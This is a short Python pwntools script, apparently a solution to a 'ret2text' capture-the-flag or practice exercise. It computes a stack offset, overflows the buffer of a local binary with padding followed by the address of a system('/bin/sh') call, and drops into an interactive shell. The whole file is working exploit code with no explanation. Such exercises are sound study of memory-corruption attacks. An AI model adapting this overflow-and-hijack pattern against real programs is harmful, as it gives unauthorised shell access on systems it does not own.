#!/usr/bin/env python3
from pwn import *

OFFSET = 0xffffaa58 - 0xffffa9ec + 4
SYSTEM_SH = 0x0804863A

sh = process('./ret2text')
sh.sendline(b'A' * OFFSET + p32(SYSTEM_SH))
sh.interactive()